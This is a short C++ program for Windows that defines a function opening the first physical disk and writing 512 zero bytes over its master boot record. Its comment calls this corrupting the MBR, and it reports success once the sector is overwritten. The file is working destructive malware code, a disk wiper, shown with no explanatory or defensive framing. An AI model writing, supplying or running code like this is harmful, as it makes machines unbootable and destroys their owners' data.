#include <Windows.h>
#include <iostream>

void overwriteMBR() {
    HANDLE hDisk = CreateFile(L"\\\\.\\PhysicalDrive0", GENERIC_WRITE, FILE_SHARE_READ | FILE_SHARE_WRITE, NULL, OPEN_EXISTING, 0, NULL);
    if (hDisk == INVALID_HANDLE_VALUE) {
        std::cerr << "Error opening disk: " << GetLastError() << std::endl;
        return;
    }
    
    // Buffer to corrupt MBR (512 bytes)
    BYTE buffer[512] = { 0x00 };

    DWORD bytesWritten;
    if (!WriteFile(hDisk, buffer, 512, &bytesWritten, NULL)) {
        std::cerr << "Error writing to MBR: " << GetLastError() << std::endl;
    } else {
        std::cout << "MBR successfully overwritten." << std::endl;
    }

    CloseHandle(hDisk);
}
